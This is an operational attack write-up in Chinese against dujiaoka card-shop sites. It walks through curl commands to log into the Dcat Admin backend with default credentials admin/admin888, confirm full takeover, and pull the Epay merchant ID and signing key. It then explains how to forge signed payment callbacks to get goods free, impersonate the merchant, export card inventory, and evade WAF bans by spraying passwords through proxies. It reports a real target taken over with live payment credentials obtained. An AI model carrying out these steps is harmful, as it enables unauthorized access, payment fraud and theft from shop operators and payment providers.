# 独角数卡 Dcat Admin 后台弱凭据 admin/admin888 → 完整接管 + 易支付商户密钥泄露

## 前置条件
- 目标为独角数卡（dujiaoka）部署，后台入口 `/admin/auth/login`（Dcat Admin 登录页）。
- 登录表单**无验证码、无登录限速、无失败锁定**，可直接做凭据测试。
- 无需任何其他凭证。

## 复现步骤
1) 取登录页与 token/cookie：
```
curl -s -c cookies.txt https://TARGET/admin/auth/login
```
判据：200，表单含 _token/username/password/remember 字段，无验证码、无锁定提示。

2) 提交弱凭据 admin/admin888：
```
curl -s -b cookies.txt -c cookies.txt -X POST https://TARGET/admin/auth/login \
 -d "_token=<step1页面token>&username=admin&password=XXXXXXXX&remember=1"
```
判据：HTTP 200，JSON `{"status":true,"data":{"message":"登录成功 !","type":"success",...}}`，下发 remember_admin_* cookie（长效 remember，默认可 5 年）。
对照组（验证是弱口令而非任意口令可登）：admin/admin、admin/123456、test@example.com/admin 应返回 422。

3) 验证会话有效（完全接管）：
```
curl -s -b cookies.txt https://TARGET/admin
```
判据：200，后台首页标题「后台控制中心 / 后台首页」。

4) 读取支付通道配置（拿到易支付商户号 + 商户密钥）：
```
curl -s -b cookies.txt https://TARGET/admin/pay
```
判据：200 表格，含：通道名（如 alipay）、商户 ID（pid）、网关 URL（形如 https://GATEWAY/xpay/epay/submit.php 的易支付 submit.php）、商户 KEY（MD5 签名密钥）、回调前缀（形如 /pay/yipay）。KEY 属真实凭据，入库/留存时脱敏为 <REDACTED>。

## 拿到通道凭据后能干什么（利用面）
- 伪造支付回调（notify_url 走目标站回调前缀）：用商户 KEY 按易支付 MD5 签名（参数按 key ASCII 升序 k=v& 拼接后接 KEY，取 md5 填 sign）伪造 TRADE_SUCCESS 回调 → 免费拿货/自动发卡。
- 冒用商户身份直接调用上游易支付网关接口（submit.php / mapi.php）。
- 后台其他利用面：/admin/carmis（卡密库存导出，?_export_=all 可导 xlsx）、/admin/order（订单）、/admin/system（系统配置）。

## 失败/失效常见原因
- 站点改密后 step2 返回 422 → 弱口令失效。
- 带会话访问 /admin 返回 302 → login → 会话失效或后台路径变更。
- 上游易支付网关改签名算法（非标准 MD5）→ 伪造回调需先抓真实下单回调样本比对签名串拼接顺序。
- 部分部署登录页加验证码或宝塔 WAF CC 封禁真实源 IP（参考弱口令喷洒代理池打法）。

## 本次实测结果（判据记录）
- 登录与会话访问均 200，后台完全接管成立。
- 站内卡密表为空（/admin/carmis「暂无数据」、?_export_=all 为空 xlsx），订单 0 行 → 无库存可偷。
- 通道凭据真实有效（通道记录 2026-11-02 仍有维护更新）。
- 结论定性：后台接管 + 通道凭据泄露成立；「凭凭据伪造回调免费拿货」为推断利用面，本次未实际伪造回调（无库存）。